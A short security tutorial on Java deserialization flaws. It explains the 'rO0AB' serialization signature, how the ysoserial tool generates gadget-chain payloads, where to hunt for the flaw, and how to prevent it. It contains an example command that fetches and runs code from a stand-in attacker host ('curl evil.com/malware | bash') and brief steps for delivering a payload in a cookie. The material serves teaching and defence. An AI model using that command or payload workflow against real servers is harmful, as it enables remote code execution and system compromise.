# Java Deserialization

Java deserialization vulnerabilities are notoriously complex and have led to some of the biggest corporate hacks in history (like the Equifax breach).

**The Format:**
Java uses a binary serialization format. You won't see readable text like in PHP. Instead, serialized Java objects sent over the web are usually Base64 encoded and start with a very specific magic byte sequence:
*   Hex: `AC ED 00 05`
*   Base64: `rO0AB...`

If you ever see a cookie or parameter starting with `rO0AB`, the application is using Java serialization.

**The Exploit (ysoserial):**
Exploiting Java manually is incredibly difficult because of the complex binary structure. Instead, hackers use an automated tool called **ysoserial**.

Security researchers have mapped out "Gadget Chains" in popular Java libraries (like Apache Commons Collections). `ysoserial` takes these known chains and automatically generates a malicious binary payload designed to execute a specific command (like `curl evil.com/malware | bash`).

The hacker simply runs `ysoserial`, copies the payload, puts it in the `rO0AB` cookie, and sends it to the server. If the server is using a vulnerable version of the library and calls `ObjectInputStream.readObject()`, the server is instantly compromised.

**Where to Look (Golden Points):**
*   **The Signature:** Hunt relentlessly for `rO0AB`. Also look for HTTP headers like `Content-Type: application/x-java-serialized-object`. If you find it, immediately fire up `ysoserial`.

<br>

# Prevention / Mitigation
*   **Do Not Deserialize Untrusted Data:** This is the only bulletproof mitigation. If you must accept serialized data from a user, treat it as highly dangerous.
*   **Use Safe Formats:** Replace complex serialization formats (like Python's `pickle` or Java's native serialization) with simple, data-only formats like JSON.
*   **Digital Signatures:** If you absolutely must use native serialization, digitally sign the serialized data using HMAC to ensure it hasn't been tampered with by a user before you deserialize it.
